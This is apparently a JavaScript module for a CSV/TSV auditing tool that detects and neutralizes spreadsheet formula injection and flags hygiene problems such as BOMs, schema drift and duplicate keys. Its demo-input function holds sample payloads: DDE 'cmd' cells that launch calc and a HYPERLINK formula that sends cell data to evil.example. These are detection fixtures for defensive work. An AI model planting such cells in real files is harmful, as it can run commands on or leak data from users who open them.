import {
  CsvParseError,
  detectDelimiter,
  escapeRfc4180Cell,
  hasUtf8Bom,
  normalizeDelimiterArg,
  parseDelimited,
  serializeRfc4180Csv,
} from './csv.mjs';
import {
  classifyFormulaCell,
  isFormulaInjection,
  neutralizeFormulaCell,
} from './formula.mjs';
import {
  KeyColumnNotFoundError,
  analyzeDuplicateKeys,
  analyzeMixedDateFormats,
  analyzeSchemaAndStructure,
  classifyDateFormat,
  damerauLevenshtein,
  normalizeHeaderSlug,
} from './hygiene.mjs';

export {
  CsvParseError,
  KeyColumnNotFoundError,
  classifyDateFormat,
  classifyFormulaCell,
  damerauLevenshtein,
  detectDelimiter,
  escapeRfc4180Cell,
  hasUtf8Bom,
  isFormulaInjection,
  neutralizeFormulaCell,
  normalizeDelimiterArg,
  normalizeHeaderSlug,
  parseDelimited,
  serializeRfc4180Csv,
};

/**
 * Audits one or more CSV/TSV text inputs for OWASP formula injections and spreadsheet hygiene issues.
 *
 * @param {Array<{ fileName: string, text: string, rawBuffer?: Buffer|Uint8Array }>} inputs
 * @param {{ key?: string, fuzzyThreshold?: number, delimiter?: string }} [options]
 */
export function auditCsvInputs(inputs, options = {}) {
  if (!Array.isArray(inputs) || inputs.length === 0) {
    throw new CsvParseError('At least one CSV/TSV input is required.');
  }

  const parsedFiles = inputs.map((item) =>
    parseDelimited(item.text, {
      fileName: item.fileName ?? 'input.csv',
      delimiter: options.delimiter,
      rawBuffer: item.rawBuffer,
    }),
  );

  const formulaInjections = [];
  const bomFiles = [];
  let totalRows = 0;

  for (const file of parsedFiles) {
    totalRows += file.rows.length;
    if (file.bomDetected) {
      bomFiles.push({
        file: file.fileName,
        message: 'UTF-8 BOM (0xEF 0xBB 0xBF) detected at start of file',
      });
    }

    // Scan header cells for formula injections
    file.headers.forEach((headerCell, colIdx) => {
      const finding = classifyFormulaCell(headerCell);
      if (finding) {
        formulaInjections.push({
          file: file.fileName,
          rowNumber: 0,
          csvLine: file.headerLine,
          columnIndex: colIdx,
          column: headerCell.trim() || `Column_${colIdx + 1}`,
          isHeader: true,
          ...finding,
        });
      }
    });

    // Scan data cells for formula injections
    for (const row of file.rows) {
      for (let colIdx = 0; colIdx < row.cells.length; colIdx += 1) {
        const cell = row.cells[colIdx];
        const finding = classifyFormulaCell(cell);
        if (finding) {
          const colHeader =
            file.headers[colIdx]?.replace(/^\uFEFF/, '').trim() || `Column_${colIdx + 1}`;
          formulaInjections.push({
            file: file.fileName,
            rowNumber: row.rowNumber,
            csvLine: row.csvLine,
            columnIndex: colIdx,
            column: colHeader,
            isHeader: false,
            ...finding,
          });
        }
      }
    }
  }

  const { headerIssues, raggedRows, schemaDrift } = analyzeSchemaAndStructure(parsedFiles);
  const mixedDateFormats = analyzeMixedDateFormats(parsedFiles);
  const duplicates = analyzeDuplicateKeys(parsedFiles, options.key ?? null, {
    fuzzyThreshold: options.fuzzyThreshold,
  });

  const summary = {
    filesAudited: parsedFiles.length,
    totalRows,
    formulaInjectionCount: formulaInjections.length,
    bomFileCount: bomFiles.length,
    schemaDriftCount: schemaDrift.length,
    headerIssueCount: headerIssues.length,
    raggedRowCount: raggedRows.length,
    mixedDateColumnCount: mixedDateFormats.length,
    exactDuplicateCount: duplicates.exactDuplicates.length,
    fuzzyDuplicateCount: duplicates.fuzzyDuplicates.length,
    totalIssues:
      formulaInjections.length +
      bomFiles.length +
      schemaDrift.length +
      headerIssues.length +
      raggedRows.length +
      mixedDateFormats.length +
      duplicates.exactDuplicates.length +
      duplicates.fuzzyDuplicates.length,
  };

  return {
    tool: 'csv-formula-audit',
    version: '1.0.0',
    passed: summary.totalIssues === 0,
    files: parsedFiles.map((f) => ({
      fileName: f.fileName,
      sha256: f.sha256,
      delimiter: f.delimiter === '\t' ? '\\t' : f.delimiter,
      bomDetected: f.bomDetected,
      headerCount: f.headers.length,
      headers: f.headers,
      rowCount: f.rows.length,
    })),
    summary,
    findings: {
      formulaInjections,
      bomFiles,
      schemaDrift,
      headerIssues,
      raggedRows,
      mixedDateFormats,
      duplicates,
    },
  };
}

/**
 * Convenience wrapper to audit a single CSV/TSV string.
 */
export function auditCsvText(text, options = {}) {
  return auditCsvInputs(
    [{ fileName: options.fileName ?? 'input.csv', text, rawBuffer: options.rawBuffer }],
    options,
  );
}

/**
 * Sanitizes one or more CSV/TSV inputs into clean, BOM-free RFC 4180 CSV with
 * every OWASP formula-injection payload neutralized via a leading single quote (').
 */
export function sanitizeCsvInputs(inputs, options = {}) {
  if (!Array.isArray(inputs) || inputs.length === 0) {
    throw new CsvParseError('At least one CSV/TSV input is required for sanitization.');
  }

  const parsedFiles = inputs.map((item) =>
    parseDelimited(item.text, {
      fileName: item.fileName ?? 'input.csv',
      delimiter: options.delimiter,
      rawBuffer: item.rawBuffer,
    }),
  );

  let cellsNeutralized = 0;
  let bomStrippedCount = 0;

  const sanitizeCell = (raw) => {
    const str = raw === undefined || raw === null ? '' : String(raw);
    const safe = neutralizeFormulaCell(str);
    if (safe !== str.replace(/^\uFEFF/, '')) {
      cellsNeutralized += 1;
    }
    return safe;
  };

  if (parsedFiles.length === 1) {
    const file = parsedFiles[0];
    if (file.bomDetected) bomStrippedCount += 1;

    const colCount = file.headers.length;
    const safeHeaders = file.headers.map(sanitizeCell);
    const safeRows = file.rows.map((row) => {
      const len = Math.max(colCount, row.cells.length);
      const normalized = new Array(len).fill('');
      for (let i = 0; i < len; i += 1) {
        normalized[i] = sanitizeCell(row.cells[i] ?? '');
      }
      return normalized;
    });

    return {
      csv: serializeRfc4180Csv(safeHeaders, safeRows),
      headers: safeHeaders,
      rowCount: safeRows.length,
      cellsNeutralized,
      bomStrippedCount,
    };
  }

  // Multi-file union alignment preserving baseline header order
  const unifiedHeaders = [];
  const headerIndexMap = new Map();

  for (const file of parsedFiles) {
    if (file.bomDetected) bomStrippedCount += 1;
    for (const rawH of file.headers) {
      const cleaned = rawH.replace(/^\uFEFF/, '');
      if (!headerIndexMap.has(cleaned)) {
        headerIndexMap.set(cleaned, unifiedHeaders.length);
        unifiedHeaders.push(cleaned);
      }
    }
  }

  const safeHeaders = unifiedHeaders.map(sanitizeCell);
  const safeRows = [];

  for (const file of parsedFiles) {
    const colTargets = file.headers.map((h) => headerIndexMap.get(h.replace(/^\uFEFF/, '')));
    for (const row of file.rows) {
      const outRow = new Array(unifiedHeaders.length).fill('');
      for (let i = 0; i < colTargets.length; i += 1) {
        const targetIdx = colTargets[i];
        if (targetIdx !== undefined && row.cells[i] !== undefined) {
          outRow[targetIdx] = sanitizeCell(row.cells[i]);
        }
      }
      safeRows.push(outRow);
    }
  }

  return {
    csv: serializeRfc4180Csv(safeHeaders, safeRows),
    headers: safeHeaders,
    rowCount: safeRows.length,
    cellsNeutralized,
    bomStrippedCount,
  };
}

/**
 * Built-in realistic two-file demo showcasing OWASP formula injections, benign negative numbers,
 * UTF-8 BOM detection, schema header drift, mixed date formats, and exact/fuzzy duplicate keys.
 */
export function getDemoInputs() {
  const q1Csv = [
    '\uFEFFemail,full_name,company,balance_usd,signup_date,notes',
    'alice.chen@acme.io,Alice Chen,Acme Labs,-42.50,2026-01-15,"Refund processed (-42.50 is benign)"',
    'bob.patel@northstar.co,Bob Patel,"=cmd|\' /C calc\'!A0",+1250.00,01/22/2026,"=HYPERLINK(""https://evil.example/?d=""&A2,""View Invoice"")"',
    'ALICE.CHEN@ACME.IO,Alice Chen,Acme Labs,199.00,14-Feb-26,+1+1',
    'dana.kim@globex.com,Dana Kim,Globex Inc.,-120.00,2026-02-18,@SUM(1+1)*cmd|\' /C calc\'!A0',
    'evan.brooks@acme.io,Evan Brooks,Acme Labs,49.00,2026-02-20,+1-555-234-5678',
  ].join('\n');

  const q2Csv = [
    'email,full_name,company_name,balance_usd,signup_date,utm_source',
    'alcie.chen@acme.io,Alice Chen,Acme Labs,310.00,2026-03-04,webinar',
    'alice.chen+promo@acme.io,Alice Chen,Acme Labs,0.00,03/18/2026,partner',
    'fiona.wu@delta.dev,Fiona Wu,Delta Dev,-85.25,2026-03-21,organic',
  ].join('\n');

  return [
    { fileName: 'demo-leads-q1.csv', text: q1Csv },
    { fileName: 'demo-leads-q2.csv', text: q2Csv },
  ];
}
